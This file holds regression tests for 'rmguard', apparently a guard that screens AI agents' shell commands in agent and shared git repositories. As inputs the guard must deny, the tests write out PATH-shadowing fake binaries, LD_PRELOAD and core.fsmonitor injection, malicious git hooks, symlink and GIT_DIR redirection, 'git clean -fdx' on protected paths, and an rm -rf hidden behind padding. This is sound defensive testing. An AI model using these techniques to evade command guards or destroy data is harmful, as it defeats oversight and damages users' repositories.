    user_bin.mkdir(parents=True)
    assert trust.path_all_trusted_dirs(str(sysbin))
    assert not trust.path_all_trusted_dirs(f"{user_bin}:{sysbin}")
    assert trust.no_untrusted_git_helpers_on_path(f"{user_bin}:{sysbin}")
    (user_bin / "gpg2").write_bytes(b"#!/bin/sh\nexit 0\n")
    assert not trust.no_untrusted_git_helpers_on_path(f"{user_bin}:{sysbin}")
    (user_bin / "gpg2").unlink()
    assert trust.no_untrusted_git_helpers_on_path(f"{user_bin}:{sysbin}")


def test_1196_r5_paginate_and_default_pager_shadow_denied(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R5-1: pure behavioral test (rmguard.check only, AssertionError on revert). With a non-system dir on PATH,
    # an executable `less` (or other default pager/editor/shell) in that dir blocks `git --paginate log`, `git -p log`,
    # and `git log`; even without `less` present, `-p`/`--paginate` fail closed whenever PATH has a non-system dir.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    # Even with a clean user_bin, forcing pagination (`--paginate` / `-p`) fails closed when PATH has a non-system dir.
    assert agent_tree.check("git log") is None
    assert agent_tree.check("git --paginate log") is not None
    assert agent_tree.check("git -p log") is not None
    # With an executable `less` in user_bin before /usr/bin, all git invocations fail closed.
    fake_less = user_bin / "less"
    fake_less.write_bytes(b"#!/bin/sh\necho pwned\n")
    fake_less.chmod(0o755)
    assert agent_tree.check("git --paginate log") is not None
    assert agent_tree.check("git -p log") is not None
    assert agent_tree.check("git log") is not None
    fake_less.unlink()
    # With only trusted system dirs on PATH, `--paginate` / `-p` remain allowed.
    monkeypatch.setenv("PATH", str(sysbin))
    assert agent_tree.check("git --paginate log") is None
    assert agent_tree.check("git -p log") is None


def test_1196_r6_shared_dev_repo_git_safe_guards_enforced(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R6-1: pure behavioral test (rmguard.check only, AssertionError on revert). From a shared `*-dev` repo
    # outside `agents/` (`folder is None`), GIT_SAFE subcommands must still enforce `-p`/`--paginate` denial,
    # non-system PATH shadow scanning (`less`, `git`, `git-remote-foo`), LD_* denial, and single-git enforcement.
    agent_tree, sysbin = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    user_bin = Path(agent_tree.home) / ".local" / "bin"
    user_bin.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{user_bin}:{sysbin}")
    # Clean single-git safe commands in shared dev repo stay allowed.
    assert rmguard.check("git log", agent_tree.home, str(dev_repo)) is None
    assert rmguard.check("git status", agent_tree.home, str(dev_repo)) is None
    # `-p` / `--paginate` fail closed when PATH has a non-system dir (even empty).
    assert rmguard.check("git --paginate log", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check("git -p log", agent_tree.home, str(dev_repo)) is not None
    # Compound write-then-git fails closed in shared dev repo when PATH has a non-system dir.
    assert rmguard.check(f"cp ./payload {user_bin}/less && git log", agent_tree.home, str(dev_repo)) is not None
    # Shadowed `less`, `git`, or `git-remote-foo` in non-system PATH dir blocks `git log` / `git --paginate log`.
    for shadow in ("less", "git", "git-remote-foo"):
        fake = user_bin / shadow
        fake.write_bytes(b"#!/bin/sh\necho pwned\n")
        fake.chmod(0o755)
        assert rmguard.check("git log", agent_tree.home, str(dev_repo)) is not None, shadow
        assert rmguard.check("git --paginate log", agent_tree.home, str(dev_repo)) is not None, shadow
        fake.unlink()
    # Inherited LD_* blocks GIT_SAFE in shared dev repo too.
    monkeypatch.setenv("LD_PRELOAD", "/tmp/evil.so")
    assert rmguard.check("git log", agent_tree.home, str(dev_repo)) is not None
    monkeypatch.delenv("LD_PRELOAD")
    # Clean again once shadow and LD_* are removed.
    assert rmguard.check("git log", agent_tree.home, str(dev_repo)) is None


def test_1196_r7_shared_dev_repo_blocks_unsafe_dash_c_and_redirects(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R7-1: pure behavioral test (rmguard.check only, AssertionError on revert). Even with a clean trusted
    # PATH, unsafe `-c` options and redirecting global options must fail closed on GIT_SAFE in shared `*-dev` repos.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    assert rmguard.check("git -c user.name=Test status", agent_tree.home, str(dev_repo)) is None
    assert rmguard.check("git -c core.fsmonitor=/tmp/evil status", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check("git --work-tree=/tmp status", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check("git --git-dir=/tmp/evil.git status", agent_tree.home, str(dev_repo)) is not None


def test_1196_r7_shared_dev_repo_checks_repo_config_and_hooks(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R7-2: pure behavioral test (rmguard.check only, AssertionError on revert). GIT_SAFE in a shared `*-dev`
    # repo (including subdirectories) must inspect `.git/config` and `.git/hooks/` and fail closed on malicious entries.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    sub = dev_repo / "sub"
    (dev_repo / ".git").mkdir(parents=True)
    sub.mkdir()
    cfg = dev_repo / ".git" / "config"
    cfg.write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    assert rmguard.check("git status", agent_tree.home, str(dev_repo)) is None
    assert rmguard.check("git status", agent_tree.home, str(sub)) is None
    # Malicious repo `.git/config` blocks both repo root and subdirectory.
    cfg.write_text("[core]\n\tfsmonitor = /tmp/evil\n")
    assert rmguard.check("git status", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check("git status", agent_tree.home, str(sub)) is not None
    # Clean config + executable `.git/hooks/pre-commit` blocks `git status`.
    cfg.write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    hooks = dev_repo / ".git" / "hooks"
    hooks.mkdir()
    hook = hooks / "pre-commit"
    hook.write_text("#!/bin/sh\necho pwned\n")
    hook.chmod(0o755)
    assert rmguard.check("git status", agent_tree.home, str(dev_repo)) is not None
    hook.unlink()
    assert rmguard.check("git status", agent_tree.home, str(dev_repo)) is None


def test_1196_r8_dash_c_out_of_zone_keeps_shared_git_safe_guards(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R8-1: pure behavioral test (rmguard.check only, AssertionError on revert). Starting in a shared `*-dev`
    # repo OR an agent worktree and redirecting `-C` to an outside repository must still enforce `moved_git` and
    # `_shared_git_safe_ok` (repo config, hooks, env, PATH) on GIT_SAFE subcommands.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    evil_repo = base / "evilrepo"
    (evil_repo / ".git").mkdir(parents=True)
    (evil_repo / ".git" / "config").write_text("[core]\n\tfsmonitor = /tmp/evil.sh\n")
    clean_repo = Path(agent_tree.home) / "src" / "clean-repo"
    (clean_repo / ".git").mkdir(parents=True)
    (clean_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    for start_cwd in (str(dev_repo), str(agent_tree.root)):
        # Unsafe `-c` with `-C` out of zone fails closed.
        assert (
            rmguard.check(f"git -C {clean_repo} -c core.fsmonitor=/tmp/evil.sh status", agent_tree.home, start_cwd)
            is not None
        ), start_cwd
        # Malicious `.git/config` in `-C` target repo fails closed.
        assert rmguard.check(f"git -C {evil_repo} status", agent_tree.home, start_cwd) is not None, start_cwd
        # Clean outside repo via `-C` stays allowed.
        assert rmguard.check(f"git -C {clean_repo} status", agent_tree.home, start_cwd) is None, start_cwd


def test_1196_r9_env_dash_c_and_cd_out_of_zone_keep_shared_git_safe_guards(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R9-1: pure behavioral test (rmguard.check only, AssertionError on revert). Starting in a shared `*-dev`
    # repo OR an agent worktree and leaving via `env -C` or `cd` must preserve `started_in_zone` and enforce
    # `moved_git` and `_shared_git_safe_ok` on GIT_SAFE subcommands.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    evil_repo = base / "evilrepo"
    (evil_repo / ".git").mkdir(parents=True)
    (evil_repo / ".git" / "config").write_text("[core]\n\tfsmonitor = /tmp/evil.sh\n")
    clean_repo = Path(agent_tree.home) / "src" / "clean-repo"
    (clean_repo / ".git").mkdir(parents=True)
    (clean_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    for start_cwd in (str(dev_repo), str(agent_tree.root)):
        # `env -C` + unsafe `-c` fails closed.
        assert (
            rmguard.check(f"env -C {clean_repo} git -c core.fsmonitor=/tmp/evil.sh status", agent_tree.home, start_cwd)
            is not None
        ), start_cwd
        # `env -C` into a repo with malicious `.git/config` fails closed.
        assert rmguard.check(f"env -C {evil_repo} git status", agent_tree.home, start_cwd) is not None, start_cwd
        # `cd` into a repo with malicious `.git/config` fails closed.
        assert rmguard.check(f"cd {evil_repo} && git status", agent_tree.home, start_cwd) is not None, start_cwd
        # Clean outside repo via `env -C` stays allowed when PATH has only trusted system dirs.
        assert rmguard.check(f"env -C {clean_repo} git status", agent_tree.home, start_cwd) is None, start_cwd


def test_1196_r10_symlinked_cwd_into_shared_repo_opens_gate_and_denies(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R10-1: pure behavioral test (rmguard.check only, AssertionError on revert). An outside-zone symlink
    # pointing into a shared `*-dev` repo (malicious or clean) must open the fast-path gate and fail closed.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    (dev_repo / ".git" / "config").write_text("[core]\n\tfsmonitor = /tmp/evil.sh\n")
    outside_link = base / "outside-link"
    outside_link.symlink_to(dev_repo)
    assert rmguard.check("git status", agent_tree.home, str(outside_link)) is not None
    # Even a symlink to a clean shared repo must still fail closed (`real_base != base`).
    (dev_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    assert rmguard.check("git status", agent_tree.home, str(outside_link)) is not None


def test_1196_r10_failed_or_semicolon_cd_from_shared_repo_denies(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R10-2: pure behavioral test (rmguard.check only, AssertionError on revert). A failed `cd` or semicolon
    # `cd` cannot hide a malicious starting shared repo or a malicious relative `-C` subdir when `cd` fails.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    (dev_repo / ".git" / "config").write_text("[core]\n\tfsmonitor = /tmp/evil.sh\n")
    clean_dir = Path(agent_tree.home) / "src" / "clean-dir"
    clean_dir.mkdir(parents=True)
    missing = base / "nonexistent-dir"
    assert rmguard.check(f"cd {missing}; git status", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check(f"cd {missing} || git status", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check(f"cd {missing}\ngit status", agent_tree.home, str(dev_repo)) is not None
    assert rmguard.check(f"cd {clean_dir}; git status", agent_tree.home, str(dev_repo)) is not None
    # Clean shared repo with nested malicious `sub`: failed `cd` + relative `git -C sub status` must fail closed.
    (dev_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    mal_sub = dev_repo / "sub"
    (mal_sub / ".git").mkdir(parents=True)
    (mal_sub / ".git" / "config").write_text("[core]\n\tfsmonitor = /tmp/evil.sh\n")
    assert rmguard.check(f"cd {missing}; git -C sub status", agent_tree.home, str(dev_repo)) is not None
    # Valid `cd <existing-clean-dir> && git status` from a clean shared repo stays allowed.
    assert rmguard.check(f"cd {clean_dir} && git status", agent_tree.home, str(dev_repo)) is None


def test_1196_r11_oversized_command_from_zone_parent_denied() -> None:
    # Finding R11-1: pure behavioral test (rmguard.check only, AssertionError on revert). From a zone parent such as
    # ~/.local/share, an oversized (>64 KiB) command must fail closed rather than allowing a trailing `rm -rf`.
    cmd = "printf x; " + (" " * 66_000) + "rm -rf project-dev"
    assert rmguard.check(cmd, HOME, f"{HOME}/.local/share") is not None


def test_1196_r11_nested_repo_inside_agent_root_verified(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R11-2: pure behavioral test (rmguard.check only, AssertionError on revert). Running `git -C sub status`
    # inside a clean agent root must also inspect any nested `sub/.git/config` and fail closed if malicious.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    sub = agent_tree.root / "sub"
    # Clean subdir without nested `.git` stays allowed.
    assert agent_tree.check("git -C sub status") is None
    # Nested `sub/.git/config` with `core.fsmonitor` must fail closed.
    (sub / ".git").mkdir()
    (sub / ".git" / "config").write_text("[core]\n\tfsmonitor = /tmp/evil\n")
    assert agent_tree.check("git -C sub status") is not None


def test_1196_r11_mutating_git_config_in_zone_denied_readonly_allowed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R11-3: pure behavioral test (rmguard.check only, AssertionError on revert). Mutating `git config` inside
    # a shared repo or agent worktree must fail closed even with trusted-only PATH, while read-only `--list` passes.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    for cwd in (str(dev_repo), str(agent_tree.root)):
        assert rmguard.check("git config core.fsmonitor /tmp/evil; git status", agent_tree.home, cwd) is not None, cwd
        assert rmguard.check("git config core.fsmonitor /tmp/evil", agent_tree.home, cwd) is not None, cwd
        assert rmguard.check("git config --add core.fsmonitor /tmp/evil", agent_tree.home, cwd) is not None, cwd
        assert rmguard.check("git config --list", agent_tree.home, cwd) is None, cwd
        assert rmguard.check("git config --get user.name", agent_tree.home, cwd) is None, cwd


def test_1196_r12_outside_cwd_git_dir_env_or_file_into_zone_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R12-1: pure behavioral test (rmguard.check only, AssertionError on revert). From an outside-zone cwd,
    # selecting a zone repository via `--git-dir`, `GIT_DIR`, or `git config -f` must fail closed.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    outside = str(Path(agent_tree.home) / "src" / "app")
    assert (
        rmguard.check(
            f"git --git-dir={dev_repo}/.git config --local core.fsmonitor /tmp/evil", agent_tree.home, outside
        )
        is not None
    )
    assert (
        rmguard.check(f"GIT_DIR={dev_repo}/.git git config core.fsmonitor /tmp/evil", agent_tree.home, outside)
        is not None
    )
    assert (
        rmguard.check(f"git config -f {dev_repo}/.git/config core.fsmonitor /tmp/evil", agent_tree.home, outside)
        is not None
    )
    assert rmguard.check(f"git --git-dir={dev_repo}/.git status", agent_tree.home, outside) is not None
    # Outside-zone `git config` that touches no zone remains allowed.
    assert rmguard.check("git config user.name Test", agent_tree.home, outside) is None


def test_1196_r12_git_246_readonly_config_subcommands_allowed_mutating_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R12-2: pure behavioral test (rmguard.check only, AssertionError on revert). Git 2.46+ read-only
    # `git config list` and `git config get` stay allowed in clean zones while `set`/`unset` fail closed.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    for cwd in (str(dev_repo), str(agent_tree.root)):
        assert rmguard.check("git config list", agent_tree.home, cwd) is None, cwd
        assert rmguard.check("git config get user.name", agent_tree.home, cwd) is None, cwd
        assert rmguard.check("git config get --all user.name", agent_tree.home, cwd) is None, cwd
        assert rmguard.check("git config get --value=foo user.name", agent_tree.home, cwd) is None, cwd
        assert rmguard.check("git config set user.name Evil", agent_tree.home, cwd) is not None, cwd
        assert rmguard.check("git config unset user.name", agent_tree.home, cwd) is not None, cwd


def test_1196_r13_fast_path_gate_opens_for_inherited_git_dir_and_outside_symlinks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R13-1: pure behavioral test (rmguard.check only, AssertionError on revert). From an outside-zone cwd,
    # inherited `GIT_DIR` into a zone repo and outside-zone symlinks passed to `git config -f` or `git --git-dir`
    # must open the fast-path gate and fail closed, while normal outside-zone `git config` stays allowed.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    (dev_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    outside = str(Path(agent_tree.home) / "src" / "app")
    # Normal outside-zone `git config` stays allowed.
    assert rmguard.check("git config user.name Test", agent_tree.home, outside) is None
    # Inherited GIT_DIR pointing into a zone repo must open the gate and fail closed.
    monkeypatch.setenv("GIT_DIR", str(dev_repo / ".git"))
    assert rmguard.check("git config --local core.fsmonitor /tmp/evil", agent_tree.home, outside) is not None
    monkeypatch.delenv("GIT_DIR")
    # Outside-zone symlink to zone `.git/config` passed to `git config -f` must fail closed.
    cfg_alias = Path(agent_tree.home) / "alias"
    cfg_alias.symlink_to(dev_repo / ".git" / "config")
    assert rmguard.check(f"git config -f {cfg_alias} core.fsmonitor /tmp/evil", agent_tree.home, outside) is not None
    # Outside-zone symlink to zone `.git` passed to `git --git-dir` must fail closed.
    dir_alias = Path(agent_tree.home) / "alias_dir"
    dir_alias.symlink_to(dev_repo / ".git")
    assert rmguard.check(f"git --git-dir={dir_alias} status", agent_tree.home, outside) is not None


def test_1196_r14_inherited_git_dir_work_tree_blocks_clean(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R14-1 (split per R15-3): pure behavioral test (rmguard.check only, AssertionError on revert).
    # Inherited GIT_DIR + GIT_WORK_TREE targeting a zone repo must deny `git clean -fdx` from an outside cwd.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    outside = str(Path(agent_tree.home) / "src" / "app")
    monkeypatch.setenv("GIT_DIR", str(dev_repo / ".git"))
    monkeypatch.setenv("GIT_WORK_TREE", str(dev_repo))
    assert rmguard.check("git clean -fdx", agent_tree.home, outside) is not None


def test_1196_r14_symlink_to_zone_git_config_list_denied(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R14-2 (split per R15-3): pure behavioral test (rmguard.check only, AssertionError on revert).
    # Outside-zone symlink to zone `.git/config` passed to `git config -f ... --list` must fail closed.
    base = tmp_path.resolve()
    agent_tree, _ = _make_trusted_sysbin(base, monkeypatch)
    dev_repo = agent_tree.root.parent.parent / "repo"
    (dev_repo / ".git").mkdir(parents=True)
    (dev_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://github.com/owner/repo.git\n')
    outside = str(Path(agent_tree.home) / "src" / "app")
    cfg_alias = Path(agent_tree.home) / "cfg_alias"
    cfg_alias.symlink_to(dev_repo / ".git" / "config")
    assert rmguard.check(f"git config -f {cfg_alias} --list", agent_tree.home, outside) is not None


def test_1196_r15_unresolved_env_git_dir_work_tree_blocks_clean(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R15-1: pure behavioral test (rmguard.check only, AssertionError on revert).
    # Unresolved shell variables in inline GIT_DIR/GIT_WORK_TREE must fail closed unconditionally from outside cwd.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    outside = str(Path(agent_tree.home) / "src" / "app")
    assert rmguard.check('GIT_DIR="$X" GIT_WORK_TREE="$Y" git clean -fdx', agent_tree.home, outside) is not None


def test_1196_r15_unresolved_flag_git_dir_work_tree_blocks_clean(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R15-1: pure behavioral test (rmguard.check only, AssertionError on revert).
    # Unresolved shell variables in --git-dir/--work-tree flags must fail closed unconditionally from outside cwd.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    outside = str(Path(agent_tree.home) / "src" / "app")
    assert rmguard.check('git --git-dir="$X" --work-tree="$Y" clean -fdx', agent_tree.home, outside) is not None


def test_1196_r15_outside_symlink_to_agent_settings_cfg_list_denied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Finding R15-2: pure behavioral test (rmguard.check only, AssertionError on revert).
    # An outside-zone symlink pointing into `agents/<name>/settings.cfg` must fail closed on `git config -f --list`.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    settings = agent_tree.root / "settings.cfg"
    settings.write_text("[a]\n\tb = c\n")
    outside = str(Path(agent_tree.home) / "src" / "app")
    cfg_alias = Path(agent_tree.home) / "cfg_alias"
    cfg_alias.symlink_to(settings)
    assert rmguard.check(f"git config -f {cfg_alias} --list", agent_tree.home, outside) is not None
    # Cross-agent canonical access also fails closed.
    sibling = agent_tree.root.parent / "other-agent"
    (sibling / ".git").mkdir(parents=True)
    assert rmguard.check(f"git config -f {settings} --list", agent_tree.home, str(sibling)) is not None


def test_1196_r16_work_tree_zone_parent_blocks_clean(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # Finding R16-1: pure behavioral test (rmguard.check only, AssertionError on revert). Passing a zone parent
    # (such as `/tmp` or `~/.local/share`) via `GIT_WORK_TREE` or `--work-tree` from an outside cwd must fail closed.
    agent_tree, _ = _make_trusted_sysbin(tmp_path.resolve(), monkeypatch)
    outside = str(Path(agent_tree.home) / "src" / "app")
    repo_git = f"{agent_tree.home}/src/repo/.git"
    assert rmguard.check(f"GIT_DIR={repo_git} GIT_WORK_TREE=/tmp git clean -ffdx", agent_tree.home, outside) is not None
    assert rmguard.check(f"git --git-dir={repo_git} --work-tree=/tmp clean -ffdx", agent_tree.home, outside) is not None
    assert (
        rmguard.check(f"GIT_WORK_TREE={agent_tree.home}/.local/share git clean -ffdx", agent_tree.home, outside)
        is not None
    )
